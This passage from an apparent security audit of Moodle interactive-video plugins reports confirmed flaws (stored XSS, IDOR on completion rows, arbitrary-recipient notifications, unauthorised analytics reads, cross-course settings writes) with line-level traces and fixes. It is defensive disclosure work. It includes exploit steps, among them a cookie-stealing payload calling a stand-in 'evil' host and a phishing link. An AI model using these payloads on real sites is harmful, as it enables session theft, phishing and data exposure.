PRIVILEGE (student-level, real): post.php:964-981 default_validation does validate_context + isloggedin/isguestuser + require_capability('mod/interactivevideo:view', $context) and nothing else. local_ivreaction_create and local_ivreaction_edit_comment are registered ajax => true in db/services.php:39-46 and :63-70.

RETRIEVAL (raw): get_comments (post.php:409-742) only rewrites {mention}@@UID#n{/mention} markers at :695-710 and attaches server-rendered user pictures; returns json_encode($comments) declared PARAM_RAW in get_comments_returns (post.php:750-759).

RENDER (triple stash): amd/src/main.js:1718-1783 renderComment applies only encodeMention/encodeTimestamp to comment.text1.body (:1722-1723) — both are plain String.replace on marker patterns, neither escapes — then Templates.render('local_ivreaction/list/comments'). Chain: list/comments.mustache -> comment/comment.mustache:39 -> comment/body.mustache:22 `{{{comment.text1.body}}}`. The same partial is included by comment/reply.mustache:37 and note/note.mustache:37, and renderReply repeats the marker-only treatment.

REACH: for char2 = 'comment' get_comments returns the whole thread (no author restriction; only optional group filtering at :424-443), so any viewer of the interaction's panel — including an editing teacher, notably one opening a reported/flagged item — executes the stored markup in the Moodle origin. Core offers no mitigation: no server-side filtering of a PARAM_RAW WS payload, core/templates does not sanitize a triple stash, and Moodle ships no default CSP that would block an inline onerror.

TRAP CHECK: the cmid-means-instance-id trap does not apply — the finding makes no id-authorisation claim; it is purely storage-and-render escaping.

Corrections that do not change the verdict: (1) `{{{comment.userpicture}}}` at comment/comment.mustache:34 and comment/reply.mustache:31 is NOT part of the defect — that value is built server-side via $OUTPUT->render(new \user_picture(...)) at post.php:313-318 and :713-726, so it is trusted; only text1.body is attacker-controlled. (2) The surface is wider than one line: comment/body.mustache is shared by comments, replies and notes.

Severity high (not critical): a privileged victim must open the reaction panel of that interaction, which is a routine moderation action but still a required step.

Separate defect noticed while verifying, outside this candidate: edit_comment (post.php:818-845) loads the row by $jsondata['id'] with no ownership check and never verifies the row belongs to the validated context — an IDOR deserving its own finding.

</details>

---

### local_ivreaction update_completion: writes any user's completion row by id

**Where:** `/Users/uaiblaine/dev/moodle-local_ivreaction/classes/external/post.php:1024`  
**Verdict:** CONFIRMED

update_completion() takes $completionid from the JSON payload, reads interactivevideo_completion.completiondetails for that id (line 1004) and writes a rebuilt value back with set_field(..., ['id' => $completionid]) at line 1024. There is no check that the completion row belongs to $USER, nor that it belongs to the activity whose context was validated; the only gate is mod/interactivevideo:view on a caller-chosen context. The injected entry's annotationid, hasDetails and reportView (lines 1017-1022) are all client-supplied and reportView is stored as display HTML. Registered ajax=true in db/services.php:87.

**How it fails:** A student calls local_ivreaction_update_completion with contextid=<their own activity context> and jsondata={"completionid":<any id>,"annotationid":<any>,"reaction":"<b>done</b>"}. Another user's completion detail array is rewritten -- dropping the entry for the annotation named in the payload, which removes their recorded progress for that interaction, and injecting attacker-chosen report markup into the teacher's report view.

<details><summary>Verification</summary>

Verified end to end; I tried to refute it on four separate grounds and it survived all four.

**1. The code is exactly as described.** `/Users/uaiblaine/dev/moodle-local_ivreaction/classes/external/post.php:990-1031` is the whole method. It calls `default_validation()` (post.php:964-981), reads `$completionid = $jsondata['completionid']` (line 999), does `get_field('interactivevideo_completion', 'completiondetails', ['id' => $completionid])` (1004-1006), rebuilds the array, and writes back with `set_field(..., ['id' => $completionid])` (1024-1026). There is no `userid` predicate, no `cmid` predicate, and no comparison between the row and the validated context anywhere in the method.

**2. The cmid trap does NOT rescue this.** The trap applies to columns named `cmid`. Here the parameter is `completionid` and it is used as the row **primary key**: `db/install.xml:78` declares `interactivevideo_completion.id` as `SEQUENCE="true"` PK, and `mod_interactivevideo/locallib.php:918` aliases it exactly that way (`ac.id as completionid`). The client side confirms the same semantics — `mod_interactivevideo/amd/src/viewannotation.js:400` sets `completionid = progress.id`, which local_ivreaction's `amd/src/main.js:2263` forwards as `completionid`. So it is a globally sequential PK spanning every user, activity and course — not scoped by anything.

**3. The privilege gate is genuinely passable by a student.** `default_validation` (post.php:971-979) resolves `\context::instance_by_id()` from the **caller-supplied** contextid, calls `validate_context()`, rejects guests, then `require_capability('mod/interactivevideo:view', $context)`. `mod_interactivevideo/db/access.php:77-87` grants that capability to the `student` archetype by default. A student passes their own module context and then names any `completionid` — the context is never cross-checked against the row. Registered `ajax => true`, `type => write` in `local_ivreaction/db/services.php:85-92`, so it is reachable from the browser with the student's own sesskey.

**4. The impact is real and reaches a privileged viewer.** Two consequences, both traced:

- *Cross-user integrity.* `array_filter` at 1012-1015 drops the victim's existing detail entry for the supplied `annotationid` (carrying its `xp`/`percent`) and 1017-1023 substitutes an attacker-built entry with no `xp`. This bypasses the hardened server-side path entirely — `mod_interactivevideo/locallib.php:581-599` validates that the detail id is numeric and belongs to a gradable item on that module (covered by `tests/save_progress_test.php:413-425`), and this WS writes the column raw. The victim's *stored xp* then degrades on their next un-complete: `locallib.php:654` re-sums from `completiondetails`, and the protective floor at 658-661 only applies when `$markdone` is true.

- *Stored XSS against a teacher.* `reportView` is copied verbatim from `$jsondata['reaction']` (PARAM_RAW inside a PARAM_RAW `jsondata`, post.php:44). `mod_interactivevideo/lib.php:2884-2887` picks the entry with `type == 'reaction'` — which `update_completion` always sets — and `lib.php:2935` does `echo '<td>' . get_string($reaction->reportView . '-emoji', 'local_ivreaction') . ...`. Core returns the identifier **unescaped** for a missing string: `moodle-502/public/lib/classes/output/../string_manager_standard.php:357` returns `"[[$identifier]]"`, and the PARAM_STRINGID guard in `moodlelib.php:7094` only throws under `$CFG->debugdeveloper`, i.e. not in production. I also checked whether the preceding `$OUTPUT->image_icon()` at lib.php:2927 would abort first — `theme_config::image_url()` (`theme_config.php:1687-1705`) just builds a URL and does not throw on an unknown pix name, so execution reaches line 2935. `interactivevideo_user_complete()` is the core outline/user-activity report callback, viewed by teachers.

**One correction to the candidate's wording:** the immediate write is to `completiondetails`, not `completeditems`/`completionpercentage`, so the victim's graded completion is not erased on the spot — what is erased is their recorded detail (and per-item xp) for that interaction, which then feeds the xp recompute described above. The core claim — unauthenticated-to-that-row write of any completion row site-wide by any student — holds exactly as stated, at post.php:1024.

Severity `high` is correct: low-privilege authenticated actor, cross-course and cross-user write, plus stored XSS landing in a page rendered for an editing teacher. Not critical only because it is not a direct grade write and the XSS requires the teacher to open the outline report for the targeted user.

Fix shape: derive the module/context from the completion row (`cmid` → `get_coursemodule_from_instance('interactivevideo', $row->cmid)`), require the row's `userid === $USER->id` unless the caller holds `mod/interactivevideo:editreport` on that derived context, and confirm the derived context matches the validated one — the same pattern already applied in `mod_interactivevideo`'s `resolve_completion_context()`.

</details>

---

### local_ivreaction: notifications can be sent to any user id with attacker-controlled HTML body

**Where:** `/Users/uaiblaine/dev/moodle-local_ivreaction/classes/external/post.php:332`  
**Verdict:** CONFIRMED

create() builds the notification body from the request at lines 322-323 ($msg->fulltext = $jsondata['htmlmessage'], $msg->smalltext = $jsondata['textmessage'], both from the PARAM_RAW jsondata) and takes the recipient list from $jsondata['replyto'] at line 332, casting to int but never checking that those users are enrolled, are participants in the thread, or exist in the validated context. send_notification() (line 1244) concatenates $msg->fulltext directly into $message->fullmessagehtml. The same pattern exists in classes/reportform.php: check_access_for_dynamic_submission() requires only mod/interactivevideo:view (line 44), and process_dynamic_submission() sends to every id in the client-supplied 'owner' and 'reportto' hidden fields (lines 152-187) with the message attributed to core_user::get_support_user().

**How it fails:** A student calls local_ivreaction_create with contextid=<their own activity context>, char2="comment", replyto="2,3,4,..." enumerating every user id, and htmlmessage='<a href="https://evil/login">Your Moodle password has expired</a>'. Every user on the site receives a Moodle notification (and its email copy) carrying attacker HTML; via reportform the same message arrives from the site support user.

<details><summary>Verification</summary>

Traced end to end; the primary claim at post.php:332 is real, one secondary claim (reportform HTML) is overstated.

PRIVILEGE REQUIRED — genuinely a student.
/Users/uaiblaine/dev/moodle-local_ivreaction/classes/external/post.php:964-981 `default_validation()` does `context::instance_by_id($params['contextid'])`, `validate_context()`, `isloggedin()/isguestuser()` and `require_capability('mod/interactivevideo:view', $context)` — nothing else. /Users/uaiblaine/dev/moodle-mod_interactivevideo/db/access.php:77-87 grants `mod/interactivevideo:view` to guest, student, teacher, editingteacher, manager. So any enrolled student clears the gate, and the contextid is caller-chosen. `local_ivreaction_create` is registered `ajax => true` (db/services.php:39-46), callable directly from /lib/ajax/service.php with a sesskey.

RECIPIENT LIST IS UNCHECKED.
post.php:332-334: `$notifyusers = explode(',', $jsondata['replyto'] ?? '')` → `array_map('intval', ...)` → `array_unique()`. post.php:351-360 loops and calls `self::send_notification((int) $userid, $USER, $msg)` for every id, skipping only `$USER->id`. No enrolment check, no check that the id appears in the thread, no check against the validated context, no cap on list length. `jsondata` is PARAM_RAW (post.php:43) and the client genuinely supplies this field (amd/src/main.js:511, 619 — `replyto: defaultRecipients.join(',')`, built purely from DOM `data-userid` attributes), so `replyto="2,3,4,..."` enumerating the whole site is just a different value in the same field.

BODY IS ATTACKER-CONTROLLED RAW HTML.
post.php:322-323 `$msg->fulltext = $jsondata['htmlmessage'] ?? ''` and `$msg->smalltext = $jsondata['textmessage'] ?? ''`, both from the PARAM_RAW blob (client sends `$form.html()` / `$form.text()`, main.js:521-522). post.php:1244-1246 concatenates `$msg->fulltext` straight into `$message->fullmessagehtml` with no `clean_text`, `format_text` or `s()`.

CORE DOES NOT SAVE IT.
- `message_send()` (moodle-501/public/lib/messagelib.php:216-252) applies zero sender/recipient relationship checks on the notification branch — the contact/messaging restrictions at lines 99-158 are only reached when `!$eventdata->notification`, and post.php:1249 sets `notification = 1`. It accepts an int userto (line 218 `core_user::get_user()`).
- The only recipient filter is `message_get_providers_for_user()` (messagelib.php:593-601), which drops a provider only when `$provider->capability` is set. /Users/uaiblaine/dev/moodle-local_ivreaction/db/messages.php declares no `capability` on any of newcomment/newqa/replytome/mentionedincomment, so every user on the site is a valid recipient.
- `$DB->insert_record` (pgsql_native_moodle_database.php:1186-1195) silently drops the non-column keys (htmlmessage, replyto), so the insert at post.php:302 succeeds; every NOT NULL column of interactivevideo_log has a DEFAULT (install.xml:101-123).
- Email leg: message_output_email.php:104-105 passes `$eventdata->fullmessagehtml` unmodified to `email_to_user()` — raw attacker HTML in the mail body.
- Web leg (escalation the candidate did not claim): /message/output/popup/notifications.php is a live, login-only page linked as "See all" from the notifications popover (message/output/popup/lib.php:53). Its content-area template notification_area_content_area_content.mustache:38 emits `{{{fullmessagehtml}}}` triple-stash, and the exporter popup_notification.php:60-66 cleans only `subject` and `contexturlname`, never fullmessagehtml; the WS returns it as PARAM_RAW (popup/externallib.php:161). notification_area_control_area.js:312-316 deliberately strips contexturl so the item is not a link — clicking it renders the raw HTML in the victim's session on the Moodle origin. Stored XSS against any recipient, admins included.

CMID TRAP: does not rescue the code. `$jsondata['cmid']` is used only to build `$msg->contexturl` (post.php:324-328); no authorisation in create() derives from it, so instance-id vs course_modules.id is irrelevant here.

CORRECTION TO THE CANDIDATE. The reportform half is partly wrong. classes/reportform.php:44 `require_capability('mod/interactivevideo:view', ...)` and :156-186 sending to the client-supplied `owner`/`reportto` with `core_user::get_support_user()` as sender are real — arbitrary recipients and support-user attribution confirmed. But the body is NOT attacker-controlled HTML: reportform.php:120 reads it with `optional_param('text2', '', PARAM_TEXT)`, and PARAM_TEXT strips tags (moodle-501/public/lib/classes/param.php:838-880, `clean_param_value_text` leaves only well-formed lang/span multilang markup). Reportform yields plain-text spoofed notifications, not HTML injection. (It also does an unrelated unauthorised write: reportform.php:132 `set_field('interactivevideo_log', 'text2', ...)` on any comment id site-wide — a separate IDOR, not part of this finding.)

SEVERITY: high is correct. Student privilege, no unusual precondition, site-wide unsolicited notification+email with arbitrary HTML, plus stored XSS reachable by one click on the standard notifications page. Not critical only because the XSS leg needs the victim to open and click the notification.

FIX SHAPE: restrict `replyto`/`reportto` to users the actor can legitimately notify (thread participants resolved server-side from the parent interactivevideo_log rows, intersected with enrolled users on the derived module context), and build the notification body server-side from the stored `text1` instead of accepting `htmlmessage`/`textmessage` — at minimum pass it through `clean_text($x, FORMAT_HTML)` before post.php:1244.

</details>

---

### local_ivanalytics get_all / get_last: read any user's analytics logs with only require_login()

**Where:** `/Users/uaiblaine/dev/moodle-local_ivanalytics/classes/external/get_all.php:67`  
**Verdict:** CONFIRMED

get_all::execute() calls require_login() with no course and then passes the payload's userids, contextid and cmid straight into interactivevideo_util::get_logs_by_userids() at line 67. That helper (moodle-mod_interactivevideo/locallib.php:1377) was hardened against SQL injection but performs no authorisation of its own -- it is documented as relying on the caller to derive and check the context -- and it runs process_text() with the caller-supplied contextid, so the returned pluginfile URLs are minted in a context of the attacker's choosing. get_last.php:67 is the same shape: get_records('interactivevideo_log', ['userid' => $record['userid'], 'cmid' => $record['cmid'], 'char1' => 'analytics']) with both selectors from the payload and no capability check. Both are ajax=true (db/services.php:45, :52).

**How it fails:** A student calls local_ivanalytics_get_all with payload={"userids":[2,3,4,...],"cmid":<any instance>,"contextid":<any>} and receives every listed user's viewing-analytics logs -- watched segments, timestamps, per-user behaviour -- for activities in courses they are not enrolled in.

<details><summary>Verification</summary>

I tried to refute this and could not. The path holds end to end.

**The endpoints have no authorisation beyond being logged in.** /Users/uaiblaine/dev/moodle-local_ivanalytics/classes/external/get_all.php:61-67:

```php
require_login();
$record = json_decode($payload, true);
$cmid = $record['cmid'];
$userids = $record['userids'];
$contextid = $record['contextid'];
$logs = \interactivevideo_util::get_logs_by_userids($userids, 0, $contextid, 'analytics', $cmid);
```

Bare `require_login()` — no course, no cm, so no enrolment check. No `validate_context()`, no `require_capability()`. A grep for `require_capability|validate_context|has_capability|require_user_access` across all of local_ivanalytics/classes/ and lib.php returns **zero hits**. get_last.php:61-71 is the same shape: `get_records('interactivevideo_log', ['userid' => $record['userid'], 'cmid' => $record['cmid'], 'char1' => 'analytics'], ...)` with both selectors straight from the payload.

**The helper does not authorise on the caller's behalf.** /Users/uaiblaine/dev/moodle-mod_interactivevideo/locallib.php:1377-1410 only builds `WHERE userid IN (...) AND char1 = :type AND cmid = :cmid` and formats the rows. The SQL-injection hardening at :1384-1386 is real but orthogonal — there is no ownership or context test anywhere in the function.

**Core does not backstop it.** moodle-501/public/lib/ajax/service.php sets no context restriction, and `\core_external\external_api::call_external_function()` (moodle-501/public/lib/external/classes/external_api.php:181-281) enforces only `allowed_from_ajax`, `isloggedin()` and `require_sesskey()`. Nothing forces `validate_context()`; skipping it is silent. Both functions are `ajax => true` (db/services.php:45, :52), so a student's own sesskey — available as `M.cfg.sesskey` on any page — is the entire cost of entry.

**The cmid trap does not save it; I checked both readings.** In the JS caller (decoded from amd/build/main.min.js.map, main.js:647 and :95) the payload is built as `cmid: this.interaction`, i.e. the interactivevideo *instance* id, matching `interactivevideo_log.cmid`. So the attacker supplies an instance id, not a `course_modules.id`. Either way the selector is caller-controlled and the query is unfiltered by course, context or enrolment — the trap changes only the wording of the exploit, never its reachability. Instance ids are small sequential integers, so enumeration is trivial.

**Intent is proven by the hardened sibling.** main.js:612-657 calls `get_all` from `displayReportView()` — a teacher report path — passing the report table's user ids. The equivalent action in the already-remediated mod_interactivevideo/ajax.php:270-286 does the full job: `resolve_item_context()`, `require_login($cm->course, false, $cm)`, `require_capability('mod/interactivevideo:view', ...)`, then narrows `$userids` to `$USER->id` unless the caller holds `mod/interactivevideo:viewreport`. The web service reaches the same helper with none of that.  `get_last` is the learner's own-progress path (main.js:93-105, `userid: this.userid`) and equally accepts any userid.

**One sub-claim is weaker than stated.** The "pluginfile URLs minted in a context of the attacker's choosing" angle (process_text() at locallib.php:1329-1343 feeding the payload's `$contextid` to `file_rewrite_pluginfile_urls`) is technically true, but analytics log `text1/text2/text3` hold JSON arrays of watched seconds and interaction counts, not authored HTML with pluginfile tokens, so no file access follows. That does not affect the verdict — the disclosure stands on the log rows themselves.

**Failure scenario holds.** Any authenticated student POSTs to lib/ajax/service.php with `methodname: local_ivanalytics_get_all` and `payload={"userids":[2,3,...,N],"cmid":<instance id>,"contextid":1}` and receives `SELECT *` rows: userid, per-second watched segments (text1/text3), per-annotation interaction log (text2), view counts, percentages and timestamps for every listed user, in any activity in any course, with no enrolment anywhere required. High: cross-course, arbitrary-user enumeration of per-second behavioural data, reachable by the lowest authenticated role, with the same operation already gated by two capabilities in the parent plugin.

Adjacent and out of scope for this candidate, but visible in the same directory and deserving its own entry: add.php:52-84 inserts an `interactivevideo_items` row using the payload's `courseid`, and save_progress.php:52+ inserts/updates `interactivevideo_log` and reads `interactivevideo_completion` on the payload's `userid`/`cmid` — both behind nothing but `require_login()`.

</details>

---

### local_ivannotation add and local_ivanalytics add: create interaction items in any course with only require_login()

**Where:** `/Users/uaiblaine/dev/moodle-local_ivannotation/classes/external/add.php:80`  
**Verdict:** CONFIRMED

execute() calls require_login() and nothing else -- no validate_context(), no require_capability('mod/interactivevideo:edit'|':addinstance'), no check that $data['courseid'], $data['cmid'] or $data['annotationid'] relate to anything the caller may edit. Line 63 reads the course's interactivevideo_defaults row using the payload's courseid, then line 80 inserts the merged payload into interactivevideo_items. Every column of the new interaction comes from the request. local_ivanalytics/classes/external/add.php:79 is byte-for-byte the same pattern for type='analytics'. Creating an interaction is otherwise an authoring action gated by mod/interactivevideo:edit; these two endpoints bypass that gate entirely. Both are ajax=true (local_ivannotation/db/services.php, local_ivanalytics/db/services.php:31).

**How it fails:** A student calls local_ivannotation_add with annotationdata={"courseid":<any course>,"cmid":<any cm>,"annotationid":<any instance>,"contextid":<any>,"title":"...","text1":"..."}. A new interaction appears in an interactive video in a course they are not enrolled in, rendered to every learner who plays that video; with type='analytics' it also silently changes what the watchedpercentage completion rule measures for that activity.

<details><summary>Verification</summary>

Verified end to end; the candidate holds, with two nuances that do not break the attack.

1. The endpoint really is ungated.
/Users/uaiblaine/dev/moodle-local_ivannotation/classes/external/add.php:52-85 — `execute()` calls `self::validate_parameters()` (line 55) and `require_login()` (line 59), then nothing. No `validate_context()`, no `require_capability()`, no lookup tying `$data['annotationid']` to anything the caller may edit. Line 62 takes `$courseid` straight from the decoded payload, line 80 inserts the merged payload into `interactivevideo_items`.
/Users/uaiblaine/dev/moodle-local_ivanalytics/classes/external/add.php:52-84 is the same code with `type = 'analytics'` (line 76) and the insert at line 79.
Both are registered `'ajax' => true` (local_ivannotation/db/services.php:31-38, local_ivanalytics/db/services.php:31-37), so any authenticated session can reach them through /lib/ajax/service.php with a valid sesskey. Core does not enforce `validate_context()` — `external_api::validate_context()` (moodle-501/public/lib/external/classes/external_api.php:495) is only a helper, `call_external_function` never checks that it ran, and capabilities listed in db/services.php are informational anyway (none are listed here).

2. The privilege boundary being bypassed is real, and the in-tree sibling proves it.
`mod/interactivevideo:edit` is CONTEXT_MODULE, archetypes manager + editingteacher only (db/access.php:41-49) — students do not hold it. The canonical authoring path enforces it: classes/form/base_form.php:43-44 `check_access_for_dynamic_submission()` calls `require_capability('mod/interactivevideo:addinstance', ...)` before the insert at line 175. The structurally identical in-tree endpoint plugins/skipsegment/classes/external/add_skip.php:60-63 does `require_login()` + `validate_context()` + `require_capability('mod/interactivevideo:edit', $context)` before its insert at line 79. The two local_iv* copies dropped exactly that block.

3. The cmid-means-instance-id trap does not rescue this; it makes the target easier.
Items are read solely by `annotationid` = the interactivevideo instance id: locallib.php:100 `get_records('interactivevideo_items', ['annotationid' => $interactivevideo])`, and custom_completion.php:86-91 does the same with `$cm->instance`. `annotationid`, `cmid` and `courseid` are never derived server-side in add.php — all three come from the JSON payload, and `interactivevideo_defaults` has no cmid/annotationid column (db/install.xml:158-181), so even when a defaults row exists it cannot correct them. The attacker only needs a sequential instance id.

4. The insert succeeds and the row is consequential.
Every column of interactivevideo_items is nullable or has a DEFAULT (db/install.xml:37-64), so a minimal payload inserts cleanly; `insert_record` silently drops payload keys that are not columns. `hascompletion`, `xp`, `title`, `completiontracking`, `char1-3`, `text1-3`, `advanced`, `requiremintime` are all attacker-set. Both endpoints force `timestamp = -1`, and custom_completion.php:93-95 admits any item with `timestamp < 0` and `hascompletion == 1` into the completion denominator — so a student-injected row with `hascompletion:1` joins the required-item set of an activity they cannot complete, permanently blocking activity completion for the whole class, and feeds the XP/grade totals. The defaults lookup uses the payload's `courseid` independently of the target `annotationid`, so the attacker can point `courseid` at a course with no defaults row to keep `hascompletion` under their own control while `annotationid` targets a video in a different course.

Nuances worth recording in the fix, neither of which refutes the finding:
- Visibility is not instantaneous. `iv_items_by_cmid` (db/caches.php:37-42) has no TTL and is only invalidated by capability-gated paths (ajax.php:170, ajax.php:534-539 `update_ivitems_cache` which itself requires `mod/interactivevideo:edit`, manage.php:157, lib.php:409/867). If the target instance is already cached the injected row surfaces after the next teacher edit or cache purge — routine, but not attacker-timed. The DB row exists regardless, and custom_completion reads through the same cache.
- `annotationdata` is PARAM_TEXT, whose cleaner ends in `strip_tags` (moodle-501/public/lib/classes/param.php:838+), so JSON survives intact but tag-bearing payloads are stripped — this is item injection and completion/grade corruption, not a clean stored-XSS vector. ivannotation additionally forces `content = ''` (add.php:77).
- `local_ivanalytics_add` has no caller anywhere in the tree (only its db/services.php declaration); it is dead client-side but fully live as an endpoint, which if anything argues for deleting it rather than gating it.

Severity high, not critical: any authenticated user site-wide, no enrolment in the target course required, but impact is content/completion integrity rather than data disclosure or code execution.

</details>

---

## MEDIUM

### Poster image is interpolated unescaped into two HTML attributes on the player start screen

**Where:** `/Users/uaiblaine/dev/moodle-mod_interactivevideo/templates/player/startscreen.mustache:73`  
**Verdict:** CONFIRMED

view.php:507 renders mod_interactivevideo/player/player, which includes this partial (player.mustache:75), passing `posterimage` straight from the DB column (view.php:498). Lines 73-74 use triple-stash inside attribute values: `style="background: url({{{posterimage}}}) ..."` and `data-poster="{{{posterimage}}}"`. A stored value containing a double quote closes the attribute and lets an event handler be injected — no angle bracket is required, so even PARAM_TEXT (which only strips tags) does not neutralise it, and quicksettings_form declares the field PARAM_RAW (classes/form/quicksettings_form.php:394). view.php:537 has the same problem in hand-built HTML: `echo '<img id="posterimagehidden" style="display: none;" src="' . $posterurl . '">'` with no escaping. The value is frequently populated automatically from remote oEmbed thumbnail metadata, so it is not purely teacher-typed.

**How it fails:** An actor who can write posterimage on an activity — its own teacher, or, via the quicksettings_form defect above, a teacher from an unrelated course writing to an arbitrary instance id — stores `x" onmouseover="fetch('//evil/'+document.cookie)`. Every user who opens that activity's view.php, including site administrators and students of a course the actor has no role in, executes the script in their own session.

<details><summary>Verification</summary>

The sink, the taint path and the write path all check out; only the severity is overstated.

SINK 1 — templates/player/startscreen.mustache:73-74. Inside the `{{^displayasstartscreen}}` branch:
`{{#posterimage}}style="background: url({{{posterimage}}}) center center / cover no-repeat;"{{/posterimage}}` and `data-poster="{{{posterimage}}}"`. Triple stash is raw in Moodle's Mustache engine, and both occurrences sit inside a double-quoted attribute value, so a stored `"` terminates the attribute. The partial is reached from templates/player/player.mustache:75, rendered by view.php:507.

SINK 2 — view.php:536-537, top-level (verified unindented/unconditional): `$posterurl = $moduleinstance->posterimage != "" ? … ;` then `echo '<img id="posterimagehidden" style="display: none;" src="' . $posterurl . '">';` with no `s()`. This one is the stronger sink: it fires in BOTH template branches, and an injected `onerror=` on an `<img>` with an unloadable `src` executes with no user interaction (display:none does not suppress the error event). viewannotation.js:1416 reads that element back.

TAINT SURVIVES CLEANING. view.php:498 passes `$moduleinstance->posterimage` straight from the DB record. The only rewrite is view.php:400-419, which replaces the value with a pluginfile URL *only when* `displayoptions['usecustomposterimage']` is set — the attacker simply leaves that off. Both declared types keep double quotes:
- mod_form.php:234-240 — hidden `posterimage`, PARAM_TEXT. Verified against core (moodle-501/public/lib/classes/param.php:838 `clean_param_value_text`): it only strips tags for multilang balance; quotes are untouched, and the payload needs no angle bracket. The field is filled client-side at amd/src/mod_form.js:116 from `player.posterImage`, but nothing stops a crafted POST.
- classes/form/quicksettings_form.php:393-394 — `posterimage` declared PARAM_RAW, written verbatim at :245 and persisted by `$DB->update_record('interactivevideo', $data)` at :278. db/install.xml:27 types the column as `text`, so length is no constraint.

ESCALATION CLAIM ALSO HOLDS. quicksettings_form.php:37-46 checks `require_capability('mod/interactivevideo:edit', context::instance_by_id($contextid))` where `$contextid` is a caller-supplied parameter (:52-54, :405), while the row updated is `$data->id = $fromform->interaction` (:245) — an unrelated, caller-supplied instance id. So a teacher passing their own course-module contextid plus another course's instance id does write posterimage on an activity they have no role in. That cross-course write is a genuine privilege-boundary crossing, and it makes the XSS reach students and admins of a course the actor cannot touch.

WHY NOT HIGH. db/access.php:31-49 declares `riskbitmask => RISK_XSS` on both `mod/interactivevideo:addinstance` and `mod/interactivevideo:edit`. Under Moodle's own model, the same-course case — an editing teacher injecting script into their own activity's view page — is an accepted risk for a RISK_XSS holder, not a boundary crossing (they already control the intro editor, declared `noclean => true` at quicksettings_form.php:405-411). The part that genuinely crosses a boundary is the cross-course variant, and that depends on chaining the separate quicksettings instance-id defect rather than on this output-encoding bug alone. No unauthenticated or student-side write path exists: `posterimage` appears nowhere in ajax.php or classes/. Medium is the honest rating — real, reachable, worth fixing (escape both sinks with `{{posterimage}}` / `s()`, and ideally validate with `clean_param(..., PARAM_URL)` since the value is only ever a URL), but not high.

</details>

---

### settings_form updates an arbitrary interactivevideo_settings row and writes defaults for a course the caller never proved rights over

**Where:** `/Users/uaiblaine/dev/moodle-mod_interactivevideo/classes/form/settings_form.php:46`  
**Verdict:** CONFIRMED

manage.php:94-116 renders this form (settings tab) with courseid, contextid and userid. check_access_for_dynamic_submission() (line 46) requires mod/interactivevideo:manage on the caller-supplied contextid (lines 38-41), but process_dynamic_submission() keys the write off two other payload fields: `$data->courseid = $fromform->courseid` (line 258) and `$data->id = $fromform->id` (line 272), then `$DB->update_record('interactivevideo_settings', $data)` when id > 0, else insert (lines 282-287), followed by `$cache->set($fromform->courseid, $data)` (line 292). Both are hidden PARAM_INT fields (lines 310-314). So the row updated is chosen by row id, and the course it is attributed to is chosen by the caller. The stored payload includes `endscreentext` HTML that later becomes the default end-screen of new activities created in that course (mod_form.php:400-428). Note also that manage.php only shows this tab when the enablecoursesettings site setting is on, while the dynamic-form web service can be called regardless.

**How it fails:** A teacher with mod/interactivevideo:manage in course A submits the form with contextid=<course A context> (check passes), courseid=<course B> and id=<the interactivevideo_settings row id of course B, or any other row>. Course B's interactive-video defaults — grade, completion percentage, display options and the HTML end-screen text — are overwritten with the attacker's values and cached, and are then applied to every new interactive video created in course B.

<details><summary>Verification</summary>

Traced end to end; I could not refute it.

**Reachability.** `mod_interactivevideo\form\settings_form` extends `\core_form\dynamic_form` (settings_form.php:29), so it is invocable by any logged-in user through the core AJAX service `core_form_dynamic_form` (`lib/db/services.php:984`, `ajax => true`). `core_form\external\dynamic_form::execute()` builds the form straight from the caller's url-encoded payload — `new $formclass(null, null, 'post', '', [], true, $formdata, true)` — then, if submitted and validated, calls `process_dynamic_submission()`. `manage.php:94` is only one entry point; the site setting `enablecoursesettings` gates the *tab*, not the form class, so the WS path is open regardless.

**The check.** `\core_form\dynamic_form::__construct` calls `validate_context($this->get_context_for_dynamic_submission())` then `check_access_for_dynamic_submission()`. Here both resolve from the payload: settings_form.php:38-41 returns `context::instance_by_id($this->optional_param('contextid'))`, and :46-48 requires `mod/interactivevideo:manage` on exactly that caller-chosen context. `moodleform::optional_param()` reads `$this->_ajaxformdata` first, so every one of these values is attacker-supplied.

**The write is keyed off different payload fields.** settings_form.php:258 `$data->courseid = $fromform->courseid;`, :274 `$data->id = $fromform->id;`, then :283-288 `update_record('interactivevideo_settings', $data)` when `id > 0`, else `insert_record`. Both `courseid` and `id` are plain hidden `PARAM_INT` elements (settings_form.php:310-314), and HTML_QuickForm resolves submitted values ahead of defaults, so the values passed by `manage.php` are not binding. Nothing in the file — I read all 485 lines — ever compares `courseid`/`id` to the context the capability was checked on, and `git log` shows the file is untouched by the remediation commits (last change is upstream `4e550a1 1.5.0`).

**Cache poisoning.** settings_form.php:291-292 then does `$cache->set($fromform->courseid, $data)` on the `interactivevideo_settings` definition, which is `MODE_APPLICATION` with `staticacceleration` (db/caches.php:31-36) — i.e. site-wide and shared, not per-user.

**Impact path.** mod_form.php:399-428 reads `$cache->get($current->course)` when creating a new activity and applies `completionpercentage`, `extendedcompletion`, `displayasstartscreen`, the whole `displayoptions` blob via `setDefaults`, and the `endscreentext` HTML (declared `PARAM_RAW` with `noclean => true` at settings_form.php:379-381). lib.php:1939-1949 uses the same cache in the drag-and-drop upload handler. Both consumers additionally require `enablecoursesettings`, so on a site with that setting off the row is written but not consumed — that limits impact, it does not make the write authorised.

**Privilege boundary.** `mod/interactivevideo:manage` is `CONTEXT_COURSE`, archetypes manager + editingteacher (db/access.php:68-76). So an editing teacher holding it in course A can rewrite the settings row of course B (row ids are small sequential ints, one row per course, trivially enumerable), or re-point some other course's row at course B by submitting that row's id with `courseid = B`, destroying the victim row in the process. `id = 0` also works to insert a fresh row for course B and immediately poison the shared cache under key B.

**Trap check.** The cmid-means-instance-id trap does not apply — this form deals in `courseid` and a `interactivevideo_settings.id`, no `cmid` anywhere. `contextid` here is a genuine `context_course` id, and the flaw is precisely that authorisation is taken from it rather than from the row/course being written. No learner path is involved (the endpoint is authoring-only), so fixing it by deriving the context from `courseid` — `context_course::instance($fromform->courseid)` re-checked in `process_dynamic_submission`, plus loading the row by `courseid` instead of trusting `$fromform->id` — breaks no student.

Severity medium is right: it needs teacher privilege somewhere, and the worst consequence is cross-course integrity damage plus attacker-authored HTML seeded as another course's activity default (which only becomes stored XSS to students after a course-B teacher saves a new activity, and the capability already carries RISK_XSS within the attacker's own course).

</details>

---

### 'public' and 'posterimage' file areas are served to unauthenticated visitors, ignoring forcelogin and activity availability

**Where:** `/Users/uaiblaine/dev/moodle-mod_interactivevideo/lib.php:497`  
**Verdict:** CONFIRMED

